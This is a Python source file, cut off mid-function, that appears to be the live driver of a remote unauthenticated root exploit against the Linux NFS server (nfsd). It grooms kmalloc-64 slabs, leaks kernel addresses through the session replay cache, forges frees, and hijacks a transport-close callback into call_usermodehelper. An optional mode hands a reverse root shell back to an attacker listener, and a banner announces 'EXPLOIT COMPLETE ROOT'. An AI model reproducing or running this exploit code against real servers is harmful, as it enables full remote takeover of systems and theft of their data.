#!/usr/bin/env python3
"""TF-B (tf2) -- LIVE end-game with CORRECTION #1: a `DESTROY_SESSION` free
and an `AUTH_NULL` conn, so `kfree(P)` and `alloc_conn()` are adjacent.

WHY THIS FILE EXISTS (tf_live_findings.md sec.3-4)
  tf_live_endgame.py stops at G-LOCALITY: after `kfree(P)` 64 then 256
  kmalloc-64 allocations never reach P, and the `SEQUENCE` that was supposed
  to free P a second time (kfree_via_forge = two SEQUENCEs) runs
  alloc_conn()+free_conn() per request and steals P.  Measured in h2: P still
  held the march name after the "free", so the conn never took P and the
  post-gate (correctly) refused to fire.

  Correction #1 as implemented here:
   (a) free the three chunks with ONE `DESTROY_SESSION` of a forged vehicle,
       slots forged in ascending index = descending address (A+0x80, A+0x40,
       A) so the DESTROY leaves the freelist head at P and never allocates a
       conn (DESTROY_SESSION is not a SEQUENCE);
   (b) create the conn with `SEQUENCE(..., AUTH_NULL)` on a fresh socket X:
       with no request group_info the FIRST kmalloc-64 of the request is
       `alloc_conn()` (nfs4state.c:3982), so it takes P; no SEQUENCE between
       the free and this allocation;
   (c) the march is fatal on miss (TF_MARCH_STRICT, budget >= 256) because it
       is the only remote proof that P's slab page was the CPU slab (fast
       path kfree) at the free;
   (d) the vehicle is built AFTER the target P is chosen and rebuilt until
       `vehicle_verify` passes (`len(bad) == 0`, never <= 1);
   (e) two vehicles: v1 frees A+0x80,A+0x40,A (head P) before the conn, v2
       frees the live conn at P again (head P) so the three payload names can
       take P, P+0x40, P+0x80 in LIFO order.

  TF_KC=1 still only INSTRUMENTS (kcore + kallsyms); a remote run has neither
  in the decision path.

Backport provenance: this is `experiments/tf_live_endgame.py` (unmodified)
with the end-game replaced; everything else (wire map, oracle, triplet,
payloads) is unchanged.

WHAT THIS FILE IS
  The live driver that turns the two proven halves into root:

    TF-2 (tf_inpage_findings.md): the armed-slot replay leaks the *absolute*
      address of every successor's `cr_group_info` in the same kmalloc-96 page
      (gi at blob+0x29+0x60k); the wire gives the slot index <-> page offset
      map (geometry of the record run + the mark-proven successor graph);
      free(known address) = one forged slot, reclaim(known address) = an
      EXCHANGE_ID client owner name, and `groups_equal()` is a content oracle
      on any 64-byte chunk we can forge a slot cred onto.

    TF-6 (tf_callback_findings.md): `close(socket X)` -> XPT_CLOSE ->
      svc_delete_xprt -> call_xpt_users -> list_del_init(A+0x18) ->
      (*(A+0x28))(A+0x18) == call_usermodehelper_exec_work(sub_info = A+0x18)
      with the three 64-byte payloads at A, A+0x40, A+0x80 (self-links,
      wait=UMH_WAIT_PROC, blocking command).

  The chain (wire only, no kcore/kallsyms decision anywhere):

    1. fill96 + 42-slot victim (prime AUTH_UNIX 14 gids, mark-then-disarm
       discovery, re-prime) -> wire index<->offset map -> arm the 0x00 writer
       -> blob: 40 successors' gi addresses -> a triplet P, P+0x40, P+0x80 of
       live 14-gid group_infos of this session.
    2. slide: pass-1 vote on the page+1 window of the top slot (t = 0xF60,
       4007 bytes of page+1) and of the 0x6C0 anchor; two agreeing windows.
    3. a full-page vehicle session (42 slots, AUTH_NULL) with three forged
       principals P+0x80, P+0x40, P at ascending slot index (kfree order).
    4. gate: is P still allocated? (one name + oracle)
    5. free P (the triplet slot's own gi) -> SEQUENCE on a pre-connected
       socket X -> nfsd4_conn at P -> wire gate: a second name must NOT land
       at P (it would if P were still free: page not active).
    6. ONE DESTROY of the vehicle frees P+0x80, P+0x40, P (freelist head P).
    7. three EXCHANGE_ID owner names in LIFO order name_A, name_S, name_T.
    8. close(X) -> root helper.  Proof: /srv/nfs/shared/p (written by the
       helper, uid 0, in the VM initial namespaces).

  PAYLOAD MODES (TF_PAYLOAD)
    id     default.  The helper writes the proof file; the run is scored on it.
    shell  the helper ALSO hands over a reverse root shell to the harness
           (listener in this process, /tmp/tf_shell picks host/port).  The
           run is scored on uid=0/CapEff inside that shell.  The shell is
           spawned from call_usermodehelper_exec_work; the nfsd worker that
           called the callback stays blocked on it (no re-entry storm).
           TF_SHELL_TIMEOUT seconds to accept/probe; TF_SHELL_INTERACTIVE=1
           relays our stdin/stdout to it.  nfs2root.py sets both TF_PAYLOAD=shell
           and TF_SHELL_INTERACTIVE=1 as soon as --shell-host/--shell-port are
           given, so CLI users never spell the payload out.  The accepted
           uid=0 shell is itself the proof (the p file may be unreadable during
           nfsd's grace period).

  The ATTACK path needs no privilege: connect, prime, vote, forge, trigger.
  TF_KC=1 only INSTRUMENTS (reads /proc/kcore + /proc/kallsyms before
  zf_exploit3 installs its hooks) and scores every step; it never feeds a
  decision.

USAGE
  BOOT_ID=b1 python3 ./tf2_endgame2.py 10.0.3.50 2049 endgame
  BOOT_ID=s1 TF_PAYLOAD=shell python3 ./tf2_endgame2.py 10.0.3.50 2049 endgame
  sudo -n TF_KC=1 BOOT_ID=b1 python3 ./tf2_endgame2.py 10.0.3.50 2049 endgame
  experiments/tf2_drive.sh i60 endgame              # VM + payload + artefact pull
"""
import json
import os
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
for _p in (HERE, ROOT, os.path.join(HERE, "legacy")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

# ---------------------------------------------------------------- constants
CN = 0x40                     # kmalloc-64 object == sizeof(nfsd4_conn)
C64_FREEPTR = 0x20            # SLUB freepointer offset in kmalloc-64
SL_CRED = 0x08
SL_DATA = 0x47
OOB = 0x47
SLOT_SIZE = 0x48
SLOTS = 42
HOST = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("TF_HOST",
                                                           "10.0.3.50")
PORT = int(sys.argv[2] if len(sys.argv) > 2 else os.environ.get("TF_PORT",
                                                                "2049"))
MODE = sys.argv[3] if len(sys.argv) > 3 else os.environ.get("TF_MODE",
                                                            "endgame")
KC_ON = os.environ.get("TF_KC", "0") in ("1", "yes", "true")
# the session scan (KC.sess) costs ~15 s: off for the long runs
KC_SESS = os.environ.get("TF_KC_SESS", "1") in ("1", "yes", "true")
RPC_TIMEOUT = float(os.environ.get("TF_RPC_TIMEOUT", "120"))
MARCH_ON = os.environ.get("TF_MARCH", "0") in ("1", "yes", "true") or \
    MODE == "march"
NO_TRIGGER = os.environ.get("TF_NO_TRIGGER", "0") in ("1", "yes", "true")
FILL = int(os.environ.get("FILL", "512"))
GUARD = os.environ.get("GUARD", "1") not in ("0", "no", "false")
SAC = os.environ.get("SAC", "1") not in ("0", "no", "false")
ANCHOR = int(os.environ.get("ANCHOR", "0x60"), 0)
PROOF = os.environ.get("TF_PROOF", "/srv/nfs/shared/p")
CMD = os.environ.get("TF_CMD", "/srv/nfs/shared/x")
# id mode writes the proof file; shell mode ALSO hands an interactive root
# shell back to the attacker (the payload script reads /tmp/tf_shell).
PAYLOAD = os.environ.get("TF_PAYLOAD", "id")              # id | shell
SHELL_LISTEN = os.environ.get("TF_SHELL_BIND", "0.0.0.0")
SHELL_CONNECT = os.environ.get("TF_SHELL_HOST", "127.0.0.1")
SHELL_PORT = int(os.environ.get("TF_SHELL_PORT", "0"))
SHELL_CFG = os.environ.get("TF_SHELL_CFG", "/tmp/tf_shell")
SHELL_TIMEOUT = float(os.environ.get("TF_SHELL_TIMEOUT", "20"))
SHELL_INTERACTIVE = os.environ.get("TF_SHELL_INTERACTIVE", "0") in (
    "1", "yes", "true")
# Armed once in main(), before any grooming: the callback config must be on
# the export BEFORE the critical window.  Writing it via NFS right before the
# trigger opens new TCP connections, whose nfsd4_conn allocations (kmalloc-64)
# can take P/P+0x40/P+0x80 and disturb the forged names.  The chain is the
# same as the measured id-mode one only if nothing allocates after post_gate.
SHELL_LS = None
# Pre-trigger failures (slide lottery, march miss, gate, ...) are retried with
# a completely fresh chain: no trigger was sent, so the server state is still
# intact and a second lottery ticket is worth more than aborting.
RETRIES = max(1, int(os.environ.get("TF_RETRIES", "1")))
# TF_QUIET=1 keeps the progress lines but drops the per-mark/per-record flood
# ([J]/[D]/[P0]/[P1]/[V]/[F]); the JSONL ledger is still written in full.
QUIET = os.environ.get("TF_QUIET", "0") in ("1", "yes", "true")
# A trigger that produced no proof is normally fatal (the callback ran with a
# bad sub_info and oopsed).  If the target still answers, a fresh chain can be
# tried: the wedged transport is one xprt, nfsd's other threads keep serving.
# TF_DEBUG_DROP_S=1 skips the S placement on purpose, to test that recovery.
RETRY_TRIGGER = os.environ.get("TF_RETRY_TRIGGER", "0") in ("1", "yes", "true")
DEBUG_DROP_S = os.environ.get("TF_DEBUG_DROP_S", "0") in ("1", "yes", "true")
# TF_IMPL_NAMES=1 carries the A and S payloads in the IMPLEMENTER DOMAIN of a
# fresh client (short 8-byte owner name -> kmalloc-8) instead of a 64-byte
# cl_name: the only kmalloc-64 allocation of the request is then the verbatim
# 64-byte domain, the same path that places T reliably (10/10 remote runs on
# 2026-11-29 vs 5/6 with cl_names).
IMPL_NAMES = os.environ.get("TF_IMPL_NAMES", "1") in ("1", "yes", "true")
TRIGGERED = False
NAME_BUDGET = int(os.environ.get("TF_NAME_BUDGET", "64"))
STRICT_MARCH = os.environ.get("TF_MARCH_STRICT", "1") in ("1", "yes", "true")
MARCH_BUDGET = int(os.environ.get("TF_MARCH_BUDGET", "256"))
if STRICT_MARCH:
    MARCH_BUDGET = max(MARCH_BUDGET, 256)
DISC_MARKS = int(os.environ.get("TF_DISCOVER_MARKS", "48"))
# Fail-fast gate: on a target whose auth.unix.gid cache is served (rpc.mountd
# or rpc.idmapd), svcauth_unix_set_client() replaces the 14-gid wire cred with
# the server's cached groups for that uid.  Unknown uids then get a kmalloc-8
# groups_alloc(0), so no 64-byte group_info ever reaches the slot.  The first
# victim already shows it: ~38 64-aligned gi on a healthy target, ~5 (chance)
# on a replaced one.
PREFLIGHT = os.environ.get("TF_PREFLIGHT", "1") in ("1", "yes", "true")
PREFLIGHT_MIN_GI = int(os.environ.get("TF_PREFLIGHT_MIN_GI", "20"))
ARM_DATALEN = int(os.environ.get("TF_ARM_DATALEN", "4096"))   # ARM_DATALEN
BOOT_ID = os.environ.get("BOOT_ID", "t%d" % int(time.time()))
JSONL = os.environ.get("TF_LIVE_JSONL",
                       os.path.join(HERE, "tf2_%s.jsonl" % BOOT_ID))
T0 = time.time()

# ------------------------------------------------- instrument (before import)
SYMS, KCF, SEGS, PAGE_OFF, VMEMMAP = {}, None, [], None, None


def _kc_segs(fh):
    hdr = fh.read(64)
    if hdr[:4] != b"\x7fELF":
        raise RuntimeError("not an ELF core")
    phoff = struct.unpack_from("<Q", hdr, 0x20)[0]
    phes = struct.unpack_from("<H", hdr, 0x36)[0]
    phnum = struct.unpack_from("<H", hdr, 0x38)[0]
    out = []
    for i in range(phnum):
        fh.seek(phoff + i * phes)
        ph = fh.read(phes)
        if struct.unpack_from("<I", ph, 0)[0] != 1:
            continue
        lo = struct.unpack_from("<Q", ph, 0x10)[0]
        sz = struct.unpack_from("<Q", ph, 0x28 if phes >= 56 else 0x20)[0]
        out.append((lo, lo + sz, struct.unpack_from("<Q", ph, 0x08)[0]))
    return out


def _kc_read(addr, n):
    for lo, hi, off in SEGS:
        if lo <= addr and addr + n <= hi:
            KCF.seek(off + (addr - lo))
            return KCF.read(n)
    raise ValueError("no PT_LOAD for %#x (%d B)" % (addr, n))


if not os.environ.get("TF_KC_OFF") and (KC_ON or MODE in ("probe",)):
    try:
        for _l in open("/proc/kallsyms"):
            _p = _l.split()
            if len(_p) >= 3:
                SYMS[_p[2]] = int(_p[0], 16)
        KCF = open("/proc/kcore", "rb")
        SEGS = _kc_segs(KCF)
        PAGE_OFF = struct.unpack("<Q", _kc_read(SYMS["page_offset_base"], 8))[0] \
            if "page_offset_base" in SYMS else None
        VMEMMAP = struct.unpack("<Q", _kc_read(SYMS["vmemmap_base"], 8))[0] \
            if "vmemmap_base" in SYMS else None
    except Exception as _e:                               # noqa: BLE001
        KCF, SEGS, PAGE_OFF, VMEMMAP = None, [], None, None
        SYMS = {}

import zf_exploit3 as Z                                   # noqa: E402
import zf_exploit5 as Z5                                  # noqa: E402
import chain2 as C2                                       # noqa: E402
import tf_callback_model as M                             # noqa: E402


# ------------------------------------------------------------------ logging
_QUIET_DROP = ("[J] ", "[D] ", "[P0] ", "[P1] ", "[V] ", "[F] ")


def log(msg=""):
    if QUIET and any(m in msg for m in _QUIET_DROP):
        return
    print("%7.2fs %s" % (time.time() - T0, msg), flush=True)


def rec(kind, **kw):
    d = dict(kind=kind, t=round(time.time() - T0, 3), boot=BOOT_ID, mode=MODE)
    d.update(kw)
    with open(JSONL, "a") as fh:
        fh.write(json.dumps(d, sort_keys=True, default=str) + "\n")
    log("[J] " + json.dumps(d, sort_keys=True, default=str))
    return d


def hx(v):
    return None if v is None else "%#x" % v


def _proof_local():
    """Proof as seen by an attacker that runs on the NFS server."""
    try:
        if os.path.exists(PROOF):
            with open(PROOF) as fh:
                return fh.read().strip() or None
    except OSError:
        pass
    return None


_PROOF_ERR = [None]


def _proof_remote():
    """Proof read back over NFS: it lives on the server, not on the attacker
    when the attacker is remote (e.g. host-side run behind a port-forward).
    A missing file is normal while the helper has not run yet; only report a
    distinct error once."""
    try:
        import nfs2root_final as F
        raw = F.read_file(HOST, PORT, PROOF)
        return raw.decode("utf-8", "replace").strip() or None
    except Exception as exc:                                # noqa: BLE001
        err = repr(exc)
        if not QUIET and err != _PROOF_ERR[0]:
            log("[proof] remote read: %s" % err)
            _PROOF_ERR[0] = err
        return None


def _proof_any():
    txt = _proof_local()
    return txt if txt else _proof_remote()


# 5-row block font, only the glyphs the success banner needs.
_FONT = {
    "E": ("####", "#...", "###.", "#...", "####"),
    "X": ("#..#", "#..#", ".##.", "#..#", "#..#"),
    "P": ("###.", "#..#", "###.", "#...", "#..."),
    "L": ("#...", "#...", "#...", "#...", "####"),
    "O": (".##.", "#..#", "#..#", "#..#", ".##."),
    "I": ("###", ".#.", ".#.", ".#.", "###"),
    "T": ("###", ".#.", ".#.", ".#.", ".#."),
    "C": (".###", "#...", "#...", "#...", ".###"),
    "M": ("#...#", "##.##", "#.#.#", "#...#", "#...#"),
    "R": ("###.", "#..#", "###.", "#.#.", "#..#"),
}


def _art(text):
    rows = [""] * 5
    for ch in text:
        g = _FONT.get(ch)
        if g is None:
            rows = [r + "  " for r in rows]
            continue
        for i in range(5):
            rows[i] += g[i].replace("#", "\u2588").replace(".", " ") + "  "
    return [r.rstrip() for r in rows]


def _banner(proof):
    """One unmistakable success block: EXPLOIT / COMPLETE / ROOT + id."""
    first = proof.splitlines()[0] if proof else ""
    cap = next((ln.strip() for ln in proof.splitlines()
                if ln.startswith("CapEff")), "")
    color = sys.stdout.isatty() or os.environ.get("TF_COLOR", "0") in (
        "1", "yes", "true")
    g = "\033[1;32m" if color else ""
    y = "\033[1;93m" if color else ""
    z = "\033[0m" if color else ""
    print()
    print(g + "\n".join(_art("EXPLOIT")) + z)
    print()
    print(g + "\n".join(_art("COMPLETE")) + z)
    print()
    print(y + "\n".join(_art("ROOT")) + z)
    print()
    print(y + "  " + first + z)
    if cap:
        print(y + "  " + cap + z)
    print(g + "  CVE-2026-99362 -- root on %s:%s" % (HOST, PORT) + z)
    print()


# --------------------------------------------------------------- instrument
class KC:
    """Verification only: never feeds a decision."""

    def __init__(self):
        self.on = bool(SEGS) and PAGE_OFF is not None
        self.dm_hi = (PAGE_OFF or 0) + 0x120000000
        self._near = {}

    def read(self, addr, n):
        return _kc_read(addr, n)

    def q(self, addr, off=0):
        return struct.unpack("<Q", self.read(addr + off, 8))[0]

    def canon(self, p):
        return p is not None and self.on and self.dm_hi > p >= PAGE_OFF \
            and p % 8 == 0

    def page(self, va):
        if not self.on:
            return None
        pfn = (va - PAGE_OFF) >> 12
        hdr = self.read(VMEMMAP + pfn * 64, 64)
        u = struct.unpack_from("<I", hdr, 0x28)[0]
        return dict(inuse=u & 0xFFFF, objects=(u >> 16) & 0x7FFF)

    def sess(self, sid):
        """Session struct by sessionid, validated by se_slots[] (42 slots)."""
        if not self.on:
            return None
        if sid in self._near:
            return self._near[sid]
        for lo, hi, off in SEGS:
            if not (0xffff800000000000 <= lo < 0xffffc00000000000):
                continue
            if hi - lo > 0x800000000:
                continue
            addr = lo
            while addr < hi:
                n = min(1 << 25, hi - addr)
                KCF.seek(off + (addr - lo))
                try:
                    data = KCF.read(n)
                except OSError:
                    addr += n
                    continue
                pos = 0
                while True:
                    i = data.find(sid, pos)
                    if i < 0:
                        break
                    cand = addr + i - 56
                    if cand >= 0xffff800000000000:
                        try:
                            sl = [self.q(cand + 176 + 8 * k) for k in range(SLOTS)]
                        except ValueError:
                            sl = []
                        if sl and all(sl) and len({a & ~0xFFF for a in sl}) <= 2:
                            self._near[sid] = cand
                            return cand
                    pos = i + 1
                addr += n
        return None


KCX = KC()


# ---------------------------------------------------------------- the leak
# Every SEQUENCE carries this cred instead of AUTH_NULL.  svcauth_unix_accept
# (net/sunrpc/svcauth_unix.c) does NOT validate uid/gid ("backwards
# compatibility with clients that use -1 id's") and always sets
# cr_group_info = groups_alloc(slen) + cr_principal = kstrdup(host), so the
# cred copied into a slot by store_cache_entry() is ALWAYS ours.  With
# AUTH_NULL, cr_group_info/cr_principal are LEFTOVERS from the previous
# request served by that nfsd thread (measured: a slot inherited a victim
# group_info; and free_svc_cred() -> kfree(leftover principal) died in
# __slab_free+0x21b).  uid/gid = 0xFFFFFFFF (AUTH_NULL's value) keeps the two
# wire oracles intact: an armed slot (arm tag uid=AUTH_NULL_UID) still replays
# 11002, and a marked slot (uid=MARK_UID=0xFFFFFFFE) still answers the probe
# with 10076 (same_creds must FAIL there).
CRED_MARK = None


def install_mark_cred(ch):
    """AUTH_UNIX(-2,-2,0 gids) as the default SEQUENCE cred (runtime patch,
    this file only; zf_exploit3/zf_exploit5/chain2 are untouched)."""
    global CRED_MARK
    if CRED_MARK is None:
        CRED_MARK = Z.cred_unix(0xFFFFFFFF, 0xFFFFFFFF, (), host=b"tf2m")
    cn = ch.cn
    if getattr(cn, "_tf2_cred", False):
        return cn
    orig = cn.sequence

    def sequence(sid, seqid, cachethis, slot, tag=b"", cred=None, label=None):
        return orig(sid, seqid, cachethis, slot, tag=tag,
                    cred=CRED_MARK if cred is None else cred, label=label)
    cn.sequence = sequence
    cn._tf2_cred = True
    rec("mark_cred", uid=hx(0xFFFFFFFF), gids=0, host="tf2m")
    return cn


def blob_off(ot, oj):
    return (oj - ot) - OOB


def parse_rec(blob, ot, oj):
    o = blob_off(ot, oj)
    if o < 0 or o + SLOT_SIZE > len(blob):
        return None
    return Z.parse_slot_bytes(blob[o:o + SLOT_SIZE])


def replay(ch, sid, t, seqid=Z.MARKSEQ, cred=None, label="replay"):
    st, body, full = ch.cn.sequence(sid, seqid, 1, t, cred=cred, label=label)
    if st == Z.E_MISORDERED:
        st, body, full = ch.cn.sequence(sid, 0, 1, t, cred=cred, label=label)
    return st, body, full


def replay_window(ch, sid, t, label="window"):
    """A pure replay of slot t -> (blob, full).  Refuses anything but 11002."""
    st, body, full = replay(ch, sid, t, label=label)
    if st != Z.E_REPLAY_CACHE:
        raise Z.Abort("%s of slot %s -> %s: not the 11002 pure-read shape"
                      % (label, t, Z.status_name(st)))
    if len(full) < Z.BLOB_MIN:
        raise Z.Abort("%s: %d-byte reply" % (label, len(full)))
    shift = 80                                  # measured (2297/2297)
    blob = full[shift:shift + Z.BLOB_LEN]
    if len(blob) < Z.BLOB_LEN:
        blob = full[:Z.BLOB_LEN]
    return blob, full


def geometry_off(blob):
    """Absolute page offset of the armed slot, from the visible record run."""
    recs = Z.slot_records(blob)
    if not recs or not Z.grid_ok(recs):
        return None, len(recs)
    # the records start at the slot ABOVE the armed one (SUCC_IN_PAYLOAD)
    return Z.succ_off_from_records(len(recs)), len(recs)


def wire_map(ch, sid, nslots=SLOTS, tries=4):
    """index <-> page offset from the wire alone.

    One replay gives the *absolute* offset of its armed successor (the length
    of the record run pins 0xF60); the mark-proven successor graph propagates
    it to every other slot.  The map is accepted only when it is a bijection
    onto {0, 0x60, ..., 0xf60}."""
    succ = ch.succ_of(sid)
    pairs = [(s, t) for s, t in sorted(succ.items()) if t is not None]
    if not pairs:
        return None, None, dict(why="no proven pair")
    # lowest offsets first: the longest record run, hence the strongest vote
    best = None
    for k, (src, dst) in enumerate(pairs[:tries]):
        try:
            ch.arm_candidate(sid, src)
        except (Z.Abort, C2.Refuse) as exc:
            log("[M] arm of %s->%s refused: %s" % (src, dst, exc))
            continue
        try:
            blob, _f = replay_window(ch, sid, dst, label="map%d" % k)
        except Z.Abort as exc:
            log("[M] %s" % exc)
            continue
        # the arm left cr_group_info = GROUP_INFO in the successor `dst`:
        # clear it NOW (E_OK) so that no later store on that slot can
        # put_group_info(GROUP_INFO) (nfsd4_sequence_done+0xb4 oops).
        try:
            st_d, _q, _t = store_sweep(ch, sid, src, Z.build_disarm(),
                                       "map_disarm", 1)
            rec("map_disarm", src=src, dst=dst, status=st_d)
            if st_d in Z.STORE_OK:
                ch.armed_log = [x for x in ch.armed_log
                                if not (x["sid"] == sid and x["w"] == src)]
        except (Z.Abort, C2.Refuse) as exc:
            rec("map_disarm", src=src, dst=dst, why=str(exc)[:120])
        off, nrec = geometry_off(blob)
        if off is None:
            log("[M] %s->%s: %d record(s), broken grid" % (src, dst, nrec))
            continue
        m, why = propagate(succ, dst, off, nslots)
        rec("wire_map", anchor_idx=dst, anchor_off=hx(off), records=nrec,
            mapped=len(m), why=why,
            complete=(len(m) == nslots and
                      sorted(m.values()) == [0x60 * i for i in range(nslots)]))
        if why == "ok":
            return m, blob, dict(anchor=dst, anchor_off=off, records=nrec)
        best = (m, blob, dict(anchor=dst, anchor_off=off, records=nrec, why=why))
    if best:
        return best
    return None, None, dict(why="no usable geometry")


def propagate(succ, at_idx, at_off, nslots):
    """BFS on the successor graph from (at_idx, at_off)."""
    edges = dict(succ)
    back = {}
    for w, t in succ.items():
        if t is not None:
            back.setdefault(t, []).append(w)
    off = {at_idx: at_off}
    todo = [at_idx]
    while todo:
        i = todo.pop()
        t = edges.get(i)
        if t is not None and t not in off:
            off[t] = off[i] + Z.SLOT_STRIDE
            todo.append(t)
        for w in back.get(i, ()):
            if w not in off:
                off[w] = off[i] - Z.SLOT_STRIDE
                todo.append(w)
    vals = sorted(off.values())
    if len(off) != nslots:
        return off, "%d/%d mapped" % (len(off), nslots)
    if len(set(vals)) != nslots:
        return off, "duplicate offset"
    if vals[0] < 0 or vals[-1] > Z.SLOT_TOP_OFF:
        return off, "offset out of the page (%#x..%#x)" % (vals[0], vals[-1])
    if vals != [0x60 * i for i in range(nslots)]:
        return off, "not the 0x60 grid"
    return off, "ok"


# ------------------------------------------------------------------ oracle
def tag_short_gi(gi, uid, gid):
    t = bytearray(42)
    t[0] = 0xFA
    struct.pack_into("<I", t, 1, uid & 0xFFFFFFFF)
    struct.pack_into("<I", t, 5, gid & 0xFFFFFFFF)
    struct.pack_into("<Q", t, 9, gi & 0xFFFFFFFFFFFFFFFF)
    return bytes(t)


def arm_for(ch, sid, w, t, gi, uid, gid, label, datalen=None):
    st1 = ch.store(sid, w, C2.build_arm(datalen or ARM_DATALEN), label + "1",
                   succ_idx=t)
    if st1 not in Z.STORE_OK:
        raise Z.Abort("%s: arm store 1 -> %s" % (label, Z.status_name(st1)))
    st2 = ch.store(sid, w, tag_short_gi(gi, uid, gid), label + "2", succ_idx=t)
    if st2 not in Z.STORE_OK:
        raise Z.Abort("%s: arm store 2 -> %s" % (label, Z.status_name(st2)))
    return st1, st2


def oracle(ch, sid, w, t, G, uid, gid, gids, label="oracle", quiet=False):
    """forge sl_cred = (uid, gid, G) at slot t, replay with AUTH_UNIX(uid,gid,
    gids): 11002 iff every compared byte at G matches.  Non-destructive."""
    arm_for(ch, sid, w, t, G, uid, gid, label + "_arm")
    cred = Z.cred_unix(uid, gid, sorted(gids), host=b"tf2b")
    st, _b, _f = replay(ch, sid, t, cred=cred, label=label)
    if st == Z.E_REPLAY_CACHE:
        out = True
    elif st == Z.E_FALSE_RETRY:
        out = False
    else:
        out = None
    if not quiet:
        rec("oracle", label=label, G=hx(G), uid=uid, gid=gid, ngids=len(gids),
            status=st, name=Z.status_name(st), match=out)
    return out, st


def owner_name(nonce, gids):
    nm = bytearray(CN)
    nm[0:4] = struct.pack("<I", nonce & 0xFFFFFFFF)
    struct.pack_into("<I", nm, 4, len(gids))
    for k, g in enumerate(gids):
        struct.pack_into("<I", nm, 8 + 4 * k, g & 0xFFFFFFFF)
    return bytes(nm)


def xid(sock, name, label="xid"):
    body = (Z.p32(Z.OP_EXCHANGE_ID) + Z.p64(int.from_bytes(os.urandom(8), "big"))
            + Z.opaque(name) + Z.p32(0) + Z.p32(0) + Z.p32(0))
    st, rb, _f = sock.call(Z.compound(b"", [body]), label=label)
    st2, ops = Z.walk(rb)
    return st2, (ops[0][1] if ops else None)


# --------------------------------------------------------- free primitives
def seq_cands(ch, sid, idx):
    tracked = ch.seqid.get((sid, idx))
    out = []
    if tracked is not None:
        out += [tracked, tracked + 1]
    out += [1, 2, 3, 4, 5, 6, 0, Z.MARKSEQ, (Z.MARKSEQ + 1) & 0xFFFFFFFF,
            7, 8, 9, 10, 11, 12]
    seen, uniq = set(), []
    for q in out:
        if q not in seen:
            seen.add(q)
            uniq.append(q)
    return uniq


def store_sweep(ch, sid, idx, tag, label, cachethis, sock=None):
    """One SEQUENCE with a seqid sweep.  A wrong value is an inert 10063, an
    equal one is the inert replay branch; only sl_seqid+1 stores."""
    tried = []
    for q in seq_cands(ch, sid, idx):
        op = Z.op_sequence(sid, q, cachethis, idx)
        if sock is None:
            st = ch.cn.call([op], tag=tag, label=label, cred=CRED_MARK)[0]
        else:
            st = sock.call(Z.compound(tag, [op]), label=label)[0]
        tried.append([q, st])
        if st == Z.E_OK:
            ch.seqid[(sid, idx)] = (q + 1) & 0xFFFFFFFF
            return st, q, tried
        if st not in (Z.E_MISORDERED, Z.E_FALSE_RETRY, Z.E_REPLAY_CACHE,
                      Z.E_REP_TOO_BIG_TO_CACHE):
            break
    return (tried[-1][1] if tried else None), None, tried


def conn_control(ch):
    """Create the conn chunk's session on a DEDICATED clientid, then drain the
    callback probe that the CREATE_SESSION queues.

    nfsd4_create_session() ends with nfsd4_probe_callback(clp)
    (nfs4state.c:3744): the callback worker's nfsd4_process_cb_update() walks
    clp->cl_sessions -> se_conns (nfsd4callback.c:1355).  On the shared harness
    client that walk visits the carrier session whose conn we recycle into the
    payload, i.e. it follows cn_persession.next == a payload word -> oops and
    a held cl_lock -> laundromat soft lockup (measured i26, Workqueue:
    nfsd4_callbacks, RBX=0x0000000200000000).  A fresh client owns only S2, so
    a late probe cannot reach any other session.  This MUST run before P is
    freed: EXCHANGE_ID/CREATE_SESSION allocate kmalloc-64 objects (client
    creds, the creating transport's conn) that would otherwise take P."""
    ch.cn.cid = None
    ch.cn.csseq = 0
    ch.cn.exchange_id()
    sid, _c, _r = ch.cn.create_session(Z.MAXRESP_CACHED, 1, "conn_control")
    drain = float(os.environ.get("TF_PROBE_DRAIN", "4.0"))
    time.sleep(drain)                  # the probe walks an S2 with no X conn
    stage("conn_control", True, sid=sid.hex(), drain=drain)
    return sid


def xid_impl(sock, domain, nii_name=b"tf2impl", label="impl_id"):
    """EXCHANGE_ID carrying a 64-byte IMPLEMENTATION DOMAIN.

    The T chunk cannot be a client name's kmemdup: reclaiming the march
    name's chunk makes a new cl_name collide with the march client whose
    cl_name.data aliases the same address, so nfsd4_exchange_id() finds it,
    expires it and kfree()s the chunk (measured i28).  A group_info cannot
    carry it either (svcauth_unix_accept() calls groups_sort(), awaiting
    u32 order).  `nii_domain` is copied verbatim by xdr_netobj_dup() into
    cl_nii_domain, is NOT in any name tree, and lives as long as the client.
    The owner name stays short so compare_blob() cannot match the 64-byte
    march name."""
    body = (Z.p32(Z.OP_EXCHANGE_ID)
            + Z.p64(int.from_bytes(os.urandom(8), "big"))
            + Z.opaque(b"ti" + os.urandom(6))
            + Z.p32(0) + Z.p32(0)                 # flags, spa_how = SP4_NONE
            + Z.p32(1)                            # one implementer id
            + Z.opaque(domain) + Z.opaque(nii_name)
            + Z.p64(0) + Z.p32(0))                # nfstime4
    st, rb, _f = sock.call(Z.compound(b"", [body]), label=label)
    st2, ops = Z.walk(rb)
    return st2, (ops[0][1] if ops else None)


def free_slot(ch, sid, idx, label="free"):
    """cachethis=0 SEQUENCE: nfsd4_store_cache_entry -> free_svc_cred ->
    put_group_info/kfree(cr_principal) of THAT slot's cred."""
    return store_sweep(ch, sid, idx, b"", label, 0)


def kfree_via_forge(ch, sid, w, t, addr, label="kfree"):
    """kfree(addr) with two stores on one mark-proven pair: forge the
    successor's cr_principal = addr (cr_group_info 0), then a store on the
    successor itself runs free_svc_cred() on it.  Empty tag: no copy."""
    off = ch.offmap.get((sid, w))
    if off is not None and not Z.copy_fits(off, Z.ARM_COPY):
        raise Z.Abort("forge from %#x would spill" % off)
    st1, q1, _t = store_sweep(ch, sid, w, C2.build_forge(addr), label + "_f", 1)
    if st1 != Z.E_OK:
        raise Z.Abort("%s: forge store -> %s" % (label, Z.status_name(st1)))
    st2, q2, _t2 = store_sweep(ch, sid, t, b"", label + "_k", 0)
    rec("kfree", label=label, addr=hx(addr), w=w, t=t, forge=st1, free=st2,
        seqids=[hx(q1), hx(q2)])
    return st2


# -------------------------------------------------------------------- victim
S1_ANCHORS = [int(x, 0) for x in os.environ.get(
    "TF_ANCHORS", "0xF60,0xF00,0x6C0,0xDE0").split(",") if x.strip()]


def _s1_pre_conns(ch, n):
    """S1: connect n TCP transports BEFORE the victim's CREATE_SESSION so the
    socket/skb pages are allocated first (buddy LIFO adjacency).  Returns the
    transports; they are bound to the victim session later."""
    out = []
    cap = Z.conn_cap(ch.p.nfsd_threads, ch.p.temp_conn_cap)
